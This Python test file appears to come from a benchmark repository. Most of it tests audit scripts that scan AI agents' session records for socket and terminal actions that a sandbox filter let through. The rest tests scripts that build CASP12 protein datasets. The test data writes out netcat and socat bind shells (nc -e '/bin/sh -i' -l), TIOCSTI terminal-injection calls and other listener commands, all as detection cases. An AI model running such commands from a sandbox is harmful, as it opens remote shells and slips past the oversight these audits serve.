        write(os.path.join(runs[-1], "sessions", "t000.trace", "raw.jsonl"), json.dumps({"t": 1.0, "line": json.dumps(record)}) + "\n")
    code, out, err = run(sys.executable, AUDIT, *runs)
    want = [f"r{k:02d}" for k, (reported, _) in enumerate(PLANTED) if reported]
    assert code == 0 and out.startswith(f"{len(PLANTED)} files; {len(want)} lines matched\n"), out + err
    assert sorted(re.findall(r"^  (r\d\d)/sessions/t000\.trace/raw\.jsonl: ran; ", out, re.M)) == want, out
    assert "41234" not in out and "/abc/" not in out, "the words that matched are printed, never the line (it can hold a session's address)"
    # An audit that read nothing must not answer like one that found nothing: a path that is not there, the directory above
    # the runs (what `dfb leaderboard` takes), no argument at all.
    for script in ("own_model_calls.py", "other_stream_sockets.py"):
        audit = os.path.join(REPO, "scripts", "audit", script)
        for given, said in (([os.path.join(d, "no_such_run")], "no session record"), ([os.path.join(d, "runs")], "a directory of runs: give the runs themselves"),
                            ([runs[0], os.path.join(d, "runs")], "Nothing was audited")):
            code, out, err = run(sys.executable, audit, *given)
            assert code == 1 and said in err and not out.strip(), (script, given, out, err)
        code, out, err = run(sys.executable, audit)
        assert code == 2 and "RUN_DIRECTORY" in err and not out.strip(), (script, out, err)
        code, out, err = run(sys.executable, audit, "--help")
        assert code == 0 and "scripts/audit/" + script in out and "files;" not in out and "searched" not in out.split("\n\n")[-1], (script, out, err)
        code, out, err = run(sys.executable, audit, runs[-1], runs[-2])
        assert code == 0 and re.match(r"2 (files; 0 lines matched|session records searched; 0 with a match)\n", out), (script, out, err)


OTHER, LISTENS, TERMINAL, PAIR = ("a stream socket of another protocol than TCP", "a socket that listens", "a request of a terminal (typing into it, its line discipline)", "a pair of sockets")
ASKED = [  # (the kind it is reported under, the word that is printed for it; None: not reported), what a session ran
    (OTHER, "socket(... 262)", "python3 -c \"import socket; s = socket.socket(socket.AF_INET, socket.SOCK_STREAM, 262); s.connect(('192.0.2.7', 443))\""),
    (OTHER, "IPPROTO_MPTCP", "python3 -c \"import socket; s = socket.socket(socket.AF_INET, socket.SOCK_STREAM, socket.IPPROTO_MPTCP)\""),
    (LISTENS, "listen(", "python3 -c \"import socket; s = socket.socket(); s.listen(1); print(s.getsockname())\""),
    (LISTENS, "nc -l", "nc -v -l 41234 > got.txt"),
    (LISTENS, "socat ... LISTEN", "socat TCP-LISTEN:41234,fork,bind=192.0.2.7 EXEC:/bin/cat"),
    (LISTENS, "http.server", "python3 -m http.server 41234 --bind 192.0.2.7"),
    (LISTENS, "createServer", "node -e \"require('net').createServer(c => c.end()).unref()\""),
    (TERMINAL, "TIOCSTI", "python3 -c \"import fcntl, termios; fcntl.ioctl(0, termios.TIOCSTI, b'x')\""),
    (TERMINAL, "0x5423", "perl -e 'ioctl(STDIN, 0x5423, pack(q(i), 2))'"),
    (PAIR, "socketpair", "python3 -c \"import socket; a, b = socket.socketpair(socket.AF_UNIX, socket.SOCK_DGRAM)\""),
    # commands of several lines (a line break or a tab of a command stands in the record as an escape), and other ordinary forms
    (LISTENS, "nc -l", "cd /work\nnc -l 41234 &"),
    (LISTENS, "nc -l", "ncat --listen 41234 > got.txt"),
    (LISTENS, "listen(", "cat > s.c <<'E'\nint main(void) {\n\tlisten(fd, 5);\n}\nE"),
    (LISTENS, "listen(", "printf 'int main(){return listen(socket(2, 1, 0), 5);}' > l.c && cc l.c && ./a.out"),
    (LISTENS, "create_server", "python3 -c \"import socket; s = socket.create_server(('192.0.2.7', 41234))\""),
    (LISTENS, ".Listen", "cat > l.go <<'E'\npackage main\nimport \"net\"\nfunc main() { l, _ := net.Listen(\"tcp\", \":41234\"); l.Accept() }\nE\ngo run l.go"),
    (TERMINAL, "ioctl(... 21522)", "python3 -c \"import fcntl; fcntl.ioctl(0, 21522, b'x')\""),
    # the number behind a call among the arguments of ioctl, and the option that listens behind options of nc that take a value
    (TERMINAL, "ioctl(... 21522)", "python3 -c \"import fcntl, sys; fcntl.ioctl(sys.stdin.fileno(), 21522, b'x')\""),
    (TERMINAL, "ioctl(... 21539)", "python3 -c \"import fcntl, os, sys; fcntl.ioctl(os.open(os.ttyname(sys.stdin.fileno()), os.O_RDWR), 21539, bytes(4))\""),
    (LISTENS, "nc -l", "nc -w 5 -l 41234 > got.txt"),
    (LISTENS, "nc -l", "nc -e '/bin/sh -i' -s 192.0.2.7 -lp 41234"),
    (LISTENS, "nc -l", "ncat --sh-exec \"cat got.txt\" --max-conns=1 --listen 41234"),
    (LISTENS, "nc -l", "nc -v -w 5 \\\n  -l 41234"),
    # a value is read one way: what stands in quotes is one value, up to the quote it began with (a quote of its own kind inside it is escaped), also behind
    # `=` and as a part of a word; so is a command in $( ), and what stands right behind the letter of an option
    (LISTENS, "nc -l", "nc -e \"/bin/sh -c 'cat got.txt'\" -l 41234"),
    (LISTENS, "nc -l", "ncat --sh-exec \"echo \\\"a b\\\" >> got.txt\" --listen 41234"),
    (LISTENS, "nc -l", "ncat --sh-exec=\"cat got.txt\" -l 41234"),
    (LISTENS, "nc -l", "nc -p $(cat port.txt) -e \"$HOME\"/serve.sh -l"),
    (LISTENS, "nc -l", "nc -s192.0.2.7 -e/bin/sh -lp 41234"),
    # a command in backticks is one value, with blanks or as a part of a word; and nc under the names it is installed by
    (LISTENS, "nc -l", "nc -s `hostname` -l 41234"),
    (LISTENS, "nc -l", "nc -p `cat port.txt` -l"),
    (LISTENS, "nc -l", "nc -s 192.0.2.`last` -lp 41234"),
    (LISTENS, "nc -l", "nc.traditional -l -p 41234"),
    (LISTENS, "nc -l", "/bin/nc.openbsd -lk 41234"),
    # ... and under any other word behind a dot: a copy of the program
    (LISTENS, "nc -l", "cp /usr/bin/nc ./nc.static && ./nc.static -l -p 41234"),
    # socat: an address that listens in quotes, behind a value in quotes, in small letters, under its short name
    (LISTENS, "socat ... LISTEN", "socat \"TCP-LISTEN:41234,fork\" EXEC:/bin/cat"),
    (LISTENS, "socat ... LISTEN", "socat -d \"$OPTS\" tcp-listen:41234,fork exec:/bin/cat"),
    (LISTENS, "socat ... LISTEN", "socat tcp-l:41234,reuseaddr,fork exec:/bin/cat"),
    # words a tab apart, among words without a blank: a command, no run of encoded data
    (LISTENS, "nc -l", "cd\t" + "A" * 50 + "\nnc\t-l\t-p\t41234" + "\t-v" * 12),
    (None, None, "python3 fold.py --steps 2000 > log.txt"),
    (None, None, "python3 -c \"import sys; print(sorted(sys.stdlib_module_names))\"  # prints socketserver among them"),
    (None, None, "echo 'the model listens to the restraints'; grep -c glisten notes.md; python3 -c \"listener = 3; pairs = [(1, 2)]\""),
    (None, None, "cd /work\nncdu -x .\necho 21522 residues > note.txt\n\tpython3 fold.py"),
    (None, None, "nc -zv 192.0.2.7 443\nwc -l notes.md; python3 -c \"import fcntl, termios; fcntl.ioctl(1, termios.TIOCGWINSZ, bytes(8)); print(21522)\""),
    (None, None, "which nc && nc --version\nls -la"),                    # the value of an option stands on its line: `ls` is none, and nothing listens
    # ... and no word inside a value is an option of nc: each of these connects
    (None, None, "nc -e 'sh -l' 192.0.2.7 443"),
    (None, None, "nc -e \"sh -c \\\"ls -l\\\"\" 192.0.2.7 443"),
    (None, None, "ncat --sh-exec=\"ls -l\" 192.0.2.7 443"),
    (None, None, "nc -w $(wc -l < hosts.txt) 192.0.2.7 443"),
    (None, None, "nc -w `wc -l < hosts.txt` 192.0.2.7 443"),
    (None, None, "echo 'I ran `nc -w 5` and then `ls -la` there' >> notes.md"),
    # a name behind a dash or a dot is no nc (wget's -nc, a file run.nc), nor is a file whose name begins with it
    (None, None, "wget -r -nc -l 1 http://192.0.2.7/"),
    (None, None, "ls run.nc -l"),
    (None, None, "gcc -O2 nc.c -lm -o mync"),
    (None, None, "ls nc.txt -l"),
    # a socat that connects; and a word in a run of encoded data, in one line or in several, is no word of a command
    (None, None, "socat - TCP:192.0.2.7:443"),
    (None, None, "echo " + "A" * 50 + "SimpleHTTPServer" + "B" * 50),
    (None, None, "echo " + "A" * 50 + "\n" + "Q" * 30 + "/mptcp+" + "B" * 50),
    # among the arguments of ioctl a number is read whole: this one is cut by the 400th byte behind the bracket, and is no request of a terminal
    (None, None, "python3 -c \"import fcntl; fcntl.ioctl(0, " + "1 + " * 98 + "215220)\""),
]


def test_the_audit_of_what_the_filter_refuses_reports_each_kind_by_counts_and_words():
    """The second audit looked for a stream socket of another protocol alone. What else the sandbox's filter did not refuse
    in the published runs (a socket that listens, two requests of a terminal) and a pair of sockets were searched for with
    patterns that lay in no file of the repository: the statement that no published session did any of them could not be
    made again by a reader. Then the audit passed over a command that listens at the start of a line of a command of
    several lines (a line break stands in a record as an escape, after which no word began), `ncat --listen`, a call of
    listen with other arguments than two words, Python's create_server, Go's net.Listen and TIOCSTI by its decimal number.
    Then the decimal number was seen only up to the first closing bracket of the call (ioctl(sys.stdin.fileno(), 21522,
    ...) was passed over), and `nc -l` only behind options without a value (nc -w 5 -l was passed over). Then a value in
    quotes was read two ways, as one value and as a word with the next words behind it: nc -e 'sh -l' HOST PORT, which
    connects, was reported; a value ended at a quote of either kind (nc -e "/bin/sh -c '...'" -l was passed over), a
    number that the end of the 400 bytes behind ioctl's bracket cut was taken for the request, `wget -nc -l 1` for nc,
    and the text behind a command in its record for words of the command. Then a backtick ended what was read (nc -s
    `hostname` -l was passed over), a file nc.c or nc.txt before an option with an l was an nc that listens, and in a
    record as Codex prints it the quote that ends a command began a part in quotes that ran on into what the command
    had printed (an nc that connects was reported). Then a copy of nc under another suffix was passed over
    (./nc.static -l); so was a socat whose address stood in quotes, behind a value in quotes, in small letters or under
    its short name; so was a command whose words stood a tab apart among words without a blank (taken for encoded
    data); and so was, in a record of Codex, an nc or a socat whose words stood around a change of the quotes of
    Codex's wrapper (nc -p $PORT -e '/bin/sh -i' -l), and the number of a socket call that the backslashes of the
    wrapper had moved out of the call's reach."""
    d = T.scratch("audit_sockets")
    audit, runs = os.path.join(REPO, "scripts", "audit", "other_stream_sockets.py"), []
    for k, (kind, word, command) in enumerate(ASKED):
        record = {"type": "assistant", "message": {"content": [{"type": "tool_use", "name": "Bash", "input": {"command": command}}]}}
        runs.append(os.path.join(d, "runs", f"r{k:02d}"))
        write(os.path.join(runs[-1], "sessions", "t000.trace", "raw.jsonl"), json.dumps({"t": 1.0, "line": json.dumps(record)}) + "\n")
    code, out, err = run(sys.executable, audit, *runs)
    reported = [(f"r{k:02d}", kind, word) for k, (kind, word, _) in enumerate(ASKED) if kind]
    assert code == 0 and out.startswith(f"{len(ASKED)} session records searched; {len(reported)} with a match\n"), out + err
    # every kind with its counts, a kind without a match too ...
    by_kind = {kind: int(records) for kind, matches, records in re.findall(r"^   (.+?):\s+(\d+) matches in (\d+) records$", out, re.M)}
    assert by_kind == {kind: sum(1 for _, k, _ in reported if k == kind) for kind in (OTHER, LISTENS, TERMINAL, PAIR)}, out
    # ... and every record with the words that matched: the word itself, or the name of its form where anything can stand between its words
    words = {run_: found for run_, found in re.findall(r"^   (r\d\d)/sessions/t000\.trace/raw\.jsonl (\[.*\])$", out, re.M)}
    assert sorted(words) == [r for r, _, _ in reported], out
    for r, kind, word in reported:
        assert repr(word) in words[r], (r, word, words[r])
    assert "41234" not in out and "192.0.2.7" not in out and "got.txt" not in out, "the words that matched are printed, never the line (it can hold an address)"
    # runs in which nothing of the kind was done: every kind is named, with nothing
    nothing = [r for r, (kind, _, _) in zip(runs, ASKED) if not kind]
    code, out, err = run(sys.executable, audit, *nothing)
    assert code == 0 and len(nothing) == 20 and out.splitlines()[0] == "20 session records searched; 0 with a match" and len(re.findall(r": +0 matches in 0 records$", out, re.M)) == 4, out + err
    # A record as an agent program prints it has no blank between its fields, and what follows a command there is no word of it: the quote that ends the
    # command and the one that begins the next text are no part in quotes of a word (nc -w 5","description":"Show was one word, and -l the option behind it)
    printed = lambda **fields: json.dumps({"t": 1.0, "line": json.dumps({"type": "assistant", "message": {"content": [{"type": "tool_use", "name": "Bash", "input": fields}]}}, separators=(",", ":"))}) + "\n"
    # (and so with socat: the address that listens stands in the same text, not in the one behind it)
    write(os.path.join(d, "no_blanks", "sessions", "t000.trace", "raw.jsonl"), printed(command="nc -w 5", description="Show -l") + printed(command="nc -U /work/s.sock", description="Connect -l now")
          + printed(command="which socat", description="Look for LISTEN"))
    write(os.path.join(d, "no_blanks_listens", "sessions", "t000.trace", "raw.jsonl"), printed(command="nc -x \"$H\":\"$P\" -e \"$HOME\"/serve.sh -l", description="Serve"))
    # Codex prints a command in single quotes at the end of its text: the quote that ends it begins no part in quotes that runs on, through the record's own
    # quotes, to the next single quote of what the command printed (`can't -l` gave the nc before it, which connects, an option that listens)
    codex = lambda command, printed: json.dumps({"t": 1.0, "line": json.dumps({"type": "item.completed", "item": {      # noqa: E731
        "id": "item_1", "type": "command_execution", "command": f"/usr/bin/bash -c '{command}'", "aggregated_output": printed, "exit_code": 1, "status": "failed"}}, separators=(",", ":"))}) + "\n"
    write(os.path.join(d, "codex", "sessions", "t000.trace", "raw.jsonl"), codex("nc -U /work/s.sock", "can't -l") + codex("nc -w 5", "it's -l that I meant") + codex("nc -w 5", "' -l"))
    write(os.path.join(d, "codex_listens", "sessions", "t000.trace", "raw.jsonl"), codex("nc -w 5 -l 41234", "can't -l"))
    code, out, err = run(sys.executable, audit, *(os.path.join(d, name) for name in ("no_blanks", "no_blanks_listens", "codex", "codex_listens")))
    assert code == 0 and out.startswith("4 session records searched; 2 with a match\n") and "   no_blanks_listens/sessions/t000.trace/raw.jsonl [('nc -l', 1)]" in out \
        and "   codex_listens/sessions/t000.trace/raw.jsonl [('nc -l', 1)]" in out, out + err
    # Codex puts the script of a command in quotes of its own, and changes the kind of quote in the middle of a script that holds a single quote and a $:
    # the commands here stand as Codex prints `echo 'start'; nc -w $T -l 41234`, `nc -p $PORT -e '/bin/sh -i' -l` and `echo 'start'; socat -d $OPTS
    # TCP-LISTEN:41234 -`. (Read with the wrapper's quotes alone, the value of an option was no value, and each of these was passed over.) And in a script
    # that Codex puts in double quotes a quote of the script's own stands behind a backslash more: the number of a socket call 104 characters behind its
    # bracket in the record of any other program stands 144 behind it there, further than the call is read. The script alone is read with every pattern.
    as_printed = lambda command: json.dumps({"t": 1.0, "line": json.dumps({"type": "item.completed", "item": {      # noqa: E731
        "id": "item_1", "type": "command_execution", "command": command, "aggregated_output": "", "exit_code": 0, "status": "completed"}}, separators=(",", ":"))}) + "\n"
    wrapped = {"codex_dollar": ("nc -l", "/usr/bin/bash -c \"echo 'start'; nc -w \"'$T -l 41234'"), "codex_value": ("nc -l", "/usr/bin/bash -lc 'nc -p $PORT -e '\"'/bin/sh -i' -l\""),
               "codex_socat": ("socat ... LISTEN", "/usr/bin/bash -c \"echo 'start'; socat -d \"'$OPTS TCP-LISTEN:41234 -'"),
               "codex_number": ("socket(... 262)", "/usr/bin/bash -c \"python3 -c 'import socket; s = socket.socket(socket.AF_INET, socket.SOCK_STREAM, "
                                                   "{\\\"a\\\": 0, \\\"b\\\": 1, \\\"c\\\": 2, \\\"d\\\": 3, \\\"m\\\": 262}[\\\"m\\\"])'\"")}
    for name, (word, command) in wrapped.items():
        write(os.path.join(d, name, "sessions", "t000.trace", "raw.jsonl"), as_printed(command))
    # ... and a record is anything a program printed: a command that is no text, one whose quotes do not close, one that is no script in a wrapper
    write(os.path.join(d, "codex_other", "sessions", "t000.trace", "raw.jsonl"), "".join(as_printed(c) for c in (
        None, 5, True, ["/usr/bin/bash", "-c", "ls -la"], {"script": "ls -la"}, "/usr/bin/bash -c 'ls -la", "/usr/bin/bash -c \"ls -la\\", "ls -la", "/usr/bin/bash -c ls -la")))
    code, out, err = run(sys.executable, audit, *(os.path.join(d, name) for name in (*wrapped, "codex_other")))
    assert code == 0 and not err.strip() and out.startswith("5 session records searched; 4 with a match\n"), out + err
    for name, (word, command) in wrapped.items():
        assert f"   {name}/sessions/t000.trace/raw.jsonl [({word!r}, 1)]" in out, (name, out)
    # the page of the script says what it looks for, kind by kind
    code, out, err = run(sys.executable, audit, "--help")
    assert code == 0 and all(w in out for w in ("socketpair", "TIOCSTI", "TIOCSETD", "nc -l", "262", "--listen", "create_server", "21522")), out


LONG = [  # (what a command of a session printed, the records the audit reports of it)
    # forty options of nc with a value in quotes: each value was read two ways, and the time doubled with each (26 of them took 46 seconds)
    ("nc " + " ".join("-e 'x%d'" % k for k in range(40)) + " 192.0.2.7 443", 0),
    # the options of an nc were read again from every `nc` behind it, and backslashes that no n, t or r follows from each of them: the square of the length
    ("nc -a " * 60000 + "192.0.2.7 443", 0),
    ("nc -a " * 60000 + "-w 5 -l 41234", 1),
    ("nc -" * 60000, 0),
    ("\\" * 50000 + " nc -l 41234", 1),
    # backticks, closed and not: a value in them is read once
    ("nc " + "-e `x y` " * 60000 + "192.0.2.7 443", 0),
    ("nc -a " + "`" * 300001 + " -l 41234", 0),
    ("nc " + "-a `b` " * 60000 + "-l 41234", 1),
    # the brackets behind a call of ioctl were counted byte by byte, again from every call
    ("ioctl(" * 1500000 + "21522", 1),
    # socat again and again, and a run of backslashes before a quote behind it
    ("socat -d " * 40000 + "192.0.2.7:443", 0),
    ("socat " + "\\" * 300000 + "\" TCP-LISTEN:41234", 1),
    # a command of Codex is taken out of its wrapper: a long script in one pair of quotes (taken apart by shlex.split of the standard library, 40 seconds
    # for 1.6 million characters and four times that for twice the length), and one in many pieces
    ({"command": "/usr/bin/bash -c \"echo 'start'; " + "x" * 3000000 + "; nc -w \"'$T -l 41234'"}, 1),
    ({"command": "/usr/bin/bash -c " + "'ab $c '\"d'e \"" * 150000 + "\"'; nc -w \"'$T -l 41234'"}, 1),
]


def test_the_time_of_the_audit_grows_with_the_size_of_a_record_and_no_faster():
    """A session writes its own records, and the audit has no time limit: one command of 366 characters (an nc with forty
    values in quotes) kept it from ending, and so did, for minutes or for hours, what a short command can print (`nc -a`
    again and again, backslashes, `ioctl(`). Each record here is read within seconds; read as the audit read them, the
    first is not done after days, and four of the others not after two minutes. (A text here is what a command printed;
    the others are commands as Codex prints them, the fields of its record.)"""
    d, limit = T.scratch("audit_time"), 30
    audit = os.path.join(REPO, "scripts", "audit", "other_stream_sockets.py")
    wrong = []
    for k, (printed, reported) in enumerate(LONG):
        record = {"type": "user", "message": {"content": [{"type": "tool_result", "content": printed}]}} if isinstance(printed, str) else \
            {"type": "item.completed", "item": dict(printed, id="item_1", type="command_execution", aggregated_output="", exit_code=0, status="completed")}
        write(os.path.join(d, f"r{k}", "sessions", "t000.trace", "raw.jsonl"), json.dumps({"t": 1.0, "line": json.dumps(record)}) + "\n")
        try:
            said = run(sys.executable, audit, os.path.join(d, f"r{k}"), timeout=limit)[1].splitlines()[:1]
        except subprocess.TimeoutExpired:
            said = [f"not read within {limit} seconds"]
        if said != [f"1 session records searched; {reported} with a match"]:
            wrong.append(((printed if isinstance(printed, str) else printed["command"])[:24], said))
    assert not wrong, f"the audit on a record that holds (the first characters, what it said): {wrong}"


def test_a_record_the_audit_cannot_read_is_not_counted_among_those_it_searched():
    """The audit of what the filter refuses counted every record it was given as searched, and one it could not open gave
    no match: `1 session records searched; 0 with a match` and exit code 0 for a record nobody had read, as for one in
    which nothing was found. Such a record is counted and named apart, and the audit ends with exit code 1, whatever
    the other records hold. (A record that is a directory here: no account can read that as a file.)"""
    d = T.scratch("audit_unread")
    audit = os.path.join(REPO, "scripts", "audit", "other_stream_sockets.py")
    record = lambda command: json.dumps({"t": 1.0, "line": json.dumps({"type": "assistant", "message": {"content": [{"type": "tool_use", "name": "Bash", "input": {"command": command}}]}})}) + "\n"  # noqa: E731
    write(os.path.join(d, "listens", "sessions", "t000.trace", "raw.jsonl"), record("nc -l 41234"))
    write(os.path.join(d, "clean", "sessions", "t000.trace", "raw.jsonl"), record("ls -la"))
    for run_ in ("unread", "partly"):
        os.makedirs(os.path.join(d, run_, "sessions", "t000.trace", "raw.jsonl"))
    write(os.path.join(d, "partly", "sessions", "t001.trace", "raw.jsonl"), record("ls -la"))
    # the record alone: nothing was searched
    code, out, err = run(sys.executable, audit, os.path.join(d, "unread"))
    assert code == 1 and out.splitlines()[0] == "0 session records searched; 0 with a match", (code, out, err)
    assert err.strip() == "1 session records could not be read and were not searched: unread/sessions/t000.trace/raw.jsonl", err
    # among others: they are searched and reported as ever, and the end is an error all the same
    code, out, err = run(sys.executable, audit, *(os.path.join(d, run_) for run_ in ("listens", "unread", "clean", "partly")))
    assert code == 1 and out.splitlines()[0] == "3 session records searched; 1 with a match" and "   listens/sessions/t000.trace/raw.jsonl [('nc -l', 1)]" in out, (code, out, err)
    assert err.strip() == "2 session records could not be read and were not searched: unread/sessions/t000.trace/raw.jsonl, partly/sessions/t000.trace/raw.jsonl", err
    # ... and with every record read, the end is as it was
    code, out, err = run(sys.executable, audit, os.path.join(d, "listens"), os.path.join(d, "clean"))
    assert code == 0 and not err.strip() and out.splitlines()[0] == "2 session records searched; 1 with a match", (code, out, err)


def test_a_script_whose_time_runs_out_is_ended_with_the_processes_it_started():
    """What a test of this file starts is ended whole where its time runs out. Ended alone, the audit that did not end left
    its eight processes behind, one of them at work on the tests' cores for good."""
    d = T.scratch("ended_whole")

    def lives(pid):
        """Is the process there, at work or asleep? (One that has ended is on the table of processes until it is taken off: Z, then X.)"""
        try:
            with open(f"/proc/{pid}/stat") as f:
                return f.read().rsplit(")", 1)[1].split()[0] not in ("Z", "X", "x")
        except OSError:
            return False

    try:
        run("sh", "-c", f"sleep 300 & echo $! $$ > {shlex.quote(d + '/started')}; wait", timeout=3)
    except subprocess.TimeoutExpired:
        pass
    with open(d + "/started") as f:
        started = [int(x) for x in f.read().split()]
    end = time.time() + 20
    while time.time() < end and any(lives(p) for p in started):
        time.sleep(0.1)
    left = [p for p in started if lives(p)]
    for p in left:                                                      # (so that the test leaves nothing behind where it fails)
        try:
            os.kill(p, signal.SIGKILL)
        except ProcessLookupError:
            pass
    assert len(started) == 2 and not left, "a process the script started is still there"


# ------------------------------------------------------------------------------------------------ the scripts that build a dataset
def needs_numpy():
    try:
        import numpy  # noqa: F401
    except ImportError:
        T.skip("the reader of structure files needs numpy, which this Python lacks")


def test_find_pdb_takes_its_directory_as_the_other_scripts_do():
    needs_numpy()
    d = T.scratch("find_pdb")
    script = os.path.join(REPO, "datasets", "casp12", "build", "find_pdb.py")
    for given in (["--raw", os.path.join(d, "nothing")], [os.path.join(d, "nothing")]):          # by option, as every script of the build; by position, as it was
        code, out, err = run(sys.executable, script, *given)
        assert code == 1 and err.strip() == f"{d}/nothing has no domains_summary.html: datasets/casp12/build/fetch_raw.sh {d}/nothing downloads the inputs", out + err
    # a directory in which every unit has its official file or a named entry: nothing to look for, nothing is asked of anyone
    raw = os.path.join(d, "raw")
    row = "<tr><td>{k}</td><td>{t}</td><td>40</td><td>{t}-D1: 1-40</td><td>40</td><td>TBM</td><td>2016-05-04</td><td>{pdb}</td></tr>\n"
    write(raw + "/domains_summary.html", "<table>\n" + row.format(k=1, t="T0998", pdb="-") + row.format(k=2, t="T0999", pdb="5abc") + "</table>\n")
    write(raw + "/casp12.seq.txt", ">T0998 made-up\n" + "ACDEFGHIKL" * 4 + "\n>T0999 made-up\n" + "MNPQRSTVWY" * 4 + "\n")
    write(raw + "/dom/T0998-D1.pdb", "END\n")
    for given in (["--raw", raw], [raw]):
        code, out, err = run(sys.executable, script, *given)
        assert code == 0 and not out.strip() and not err.strip() and not os.path.exists(raw + "/seqsearch.json"), out + err
    code, out, err = run(sys.executable, script, "--help")
    assert code == 0 and "--raw" in out, out + err
    assert "find_pdb.py --raw RAW" in text("datasets", "casp12", "README.md")


def test_the_dataset_pages_say_what_the_reference_builds_need():
    # the reader of structure files needs numpy, and the scripts that build the references load it: the pages that give their
    # commands say so (they said `needs no package beyond Python`, and a stock python3 ended in ModuleNotFoundError)
    assert re.search(r"^import numpy", text("dfbench", "scoring", "pdbio.py"), re.M)
    loads = lambda script: bool(re.search(r"^(from pdbio import|import build_set|from dfbench\.scoring)", text("datasets", *script.split("/")), re.M))
    for script, page in (("casp16/build/build_refs.py", "casp16/README.md"), ("casp12/build/build_set.py", "casp12/README.md")):
        said = text("datasets", *page.split("/"))
        line = next(x for x in said.split("\n") if x.startswith("python3 datasets/" + script))
        assert loads(script) and "numpy" in line and "no package beyond Python" not in said, line
    assert "numpy" in text("datasets", "README.md") and "numpy" in text("README.md")
    # the page of CASP12 names, script by script, which need it and which need only Python
    rebuilding = text("datasets", "casp12", "README.md").split("## Rebuilding everything", 1)[1]
    needs, only = rebuilding.split("need numpy", 1)[0], rebuilding.split("need numpy", 1)[1].split("need only Python", 1)[0]
    for script in sorted(os.listdir(os.path.join(REPO, "datasets", "casp12", "build"))):
        if script.endswith(".py") and script != "parse_domains.py":
            where = needs if loads("casp12/build/" + script) and script != "check_scorer.py" else only
            assert f"`{script}`" in where, f"{script}: the page says the wrong thing about what it needs"


DRIVER = r'''
import importlib.util, json, sys
spec = importlib.util.spec_from_file_location("check_scorer", sys.argv[1])
M = importlib.util.module_from_spec(spec)
spec.loader.exec_module(M)
M.URL = "file://" + sys.argv[2] + "/%s.3D.srv.tar.gz"          # the organisers' archive stands on this machine: nothing is asked of the network
try:
    print("MODELS " + json.dumps(sorted(M.models(sys.argv[3], sys.argv[4]))))
except Exception as ex:
    print("FAILED " + type(ex).__name__)
'''


def test_a_failed_download_of_server_models_is_not_taken_for_a_fetched_target():
    T.needs_scorer()                                                    # (check_scorer.py loads the scorer)
    if not shutil.which("curl"):
        T.skip("not on this machine: curl")
    d = T.scratch("server_models")
    raw, www = os.path.join(d, "raw"), os.path.join(d, "www")
    os.makedirs(raw + "/server")
    os.makedirs(www)
    driver = write(d + "/driver.py", DRIVER)
    models = lambda target: run(sys.executable, driver, os.path.join(REPO, "datasets", "casp12", "build", "check_scorer.py"), www, raw, target)
    # the archive cannot be fetched: said every time, and the target is not there as if it had been fetched without a model
    for _ in range(2):
        code, out, err = models("T0999")
        assert out.strip() == "FAILED CalledProcessError" and not os.path.isdir(raw + "/server/T0999"), out + err
    # it can: the first models of the five servers, and nothing half-made is left
    with tarfile.open(www + "/T0999.3D.srv.tar.gz", "w:gz") as t:
        for name in ("Zhang-Server_TS1", "Zhang-Server_TS2", "QUARK_TS1", "BAKER-ROSETTASERVER_TS1", "RaptorX_TS1", "HHPred0_TS1", "another-server_TS1"):
            info = tarfile.TarInfo("T0999/" + name)
            info.size = 4
            t.addfile(info, io.BytesIO(b"END\n"))
    code, out, err = models("T0999")
    assert out.strip() == "MODELS " + json.dumps(["005", "092", "119", "183", "479"]), out + err
    assert sorted(os.listdir(raw + "/server")) == ["T0999"] and sorted(os.listdir(raw + "/server/T0999")) == [f"T0999TS{g}_1" for g in ("005", "092", "119", "183", "479")]
    # the empty directory an earlier, failed download left is not a fetched target either
    shutil.copy(www + "/T0999.3D.srv.tar.gz", www + "/T0998.3D.srv.tar.gz")
    os.makedirs(raw + "/server/T0998")
    code, out, err = models("T0998")
    assert json.loads(out.split("MODELS ", 1)[1]) == ["005", "092", "119", "183", "479"] and len(os.listdir(raw + "/server/T0998")) == 5, out + err


OURS = r'''
import importlib.util, json, sys
spec = importlib.util.spec_from_file_location("check_scorer", sys.argv[1])
M = importlib.util.module_from_spec(spec)
spec.loader.exec_module(M)
M.published = lambda raw, unit: {"479": 55.0, "183": 44.0}
M.models = lambda raw, target: {"479": "failing.pdb", "183": "good.pdb"}
M.renumber = lambda model, numbering, out: model
M.evaluate = lambda scored, reference, ranges: dict(GDT_TS=0.0, TM=0.0, error="the TM-score program ended with exit code 1") if scored == "failing.pdb" else dict(GDT_TS=43.5, TM=0.4)
got = M.differences("raw", "T0999", "T0999-D1", [], "reference.pdb", None, sys.argv[2])
print("GOT " + json.dumps([[g, pub, None if mine != mine else mine] for g, pub, mine in got]))
'''


def test_a_model_the_scoring_program_failed_on_is_no_score_in_the_comparison_with_the_organisers():
    """check_scorer.py compares the scorer with the organisers' published scores, model by model. The scorer says a
    failure of the TM-score program in the score itself (`error`, with a GDT_TS of 0) and no longer raises: that zero
    went into the comparison as a score of ours, a difference as large as the published score, also where an entry of
    the PDB is chosen by these differences. It is a model that could not be scored, as before the scorer changed."""
    T.needs_scorer()                                                    # (check_scorer.py loads the scorer)
    d = T.scratch("check_scorer_failed_program")
    code, out, err = run(sys.executable, write(d + "/ours.py", OURS), os.path.join(REPO, "datasets", "casp12", "build", "check_scorer.py"), d)
    assert code == 0 and "GOT " in out, out + err
    assert json.loads(out.split("GOT ", 1)[1]) == [["479", 55.0, None], ["183", 44.0, 43.5]], f"the zero of a program that failed stands in the comparison as a score: {out}"
    assert "could not score T0999-D1 479" in out and "the TM-score program ended with exit code 1" in out, out
    from dfbench.scoring import score                                   # the scorer's side of it: a failed program is said in the score, with zeros
    with open(score.__file__) as f:
        assert "out['error'] = failed" in f.read(), "how dfbench/scoring/score.py says that the TM-score program failed"


# Stands for a curl whose transfer is cut: part of a file lies where it was told to write (-o), and it ends with curl's code for a time that ran out.
CUT = '''#!/bin/sh
while [ $# -gt 0 ]; do [ "$1" = -o ] && out=$2; shift; done
head -c 2000 /dev/zero > "$out"
exit 28
'''


def casp12_downloads(d, named):
    """A made-up repository with the build of CASP12 in it, and made-up downloads: targets T0901, T0902, ... of one unit of 40
    residues each, in the order of `named`: "-" (the organisers have a file of the unit) or the entry of the PDB they name
    for it (which is fetched). -> (the dataset's directory, how a script is run, the downloads, the sequences by target)."""
    import test_untested as U                                           # (the made-up files of the builds' own test; loaded here, so that only these tests need that file)
    there, build, _ = U.a_build(d, "casp12")
    raw, seq = os.path.join(d, "raw"), {f"T090{k + 1}": T.sequence(901 + k, 40) for k in range(len(named))}
    write(raw + "/domains_summary.html", U.table(["#", "Target", "Length", "Domains", "Length", "Class", "Released", "PDB"],
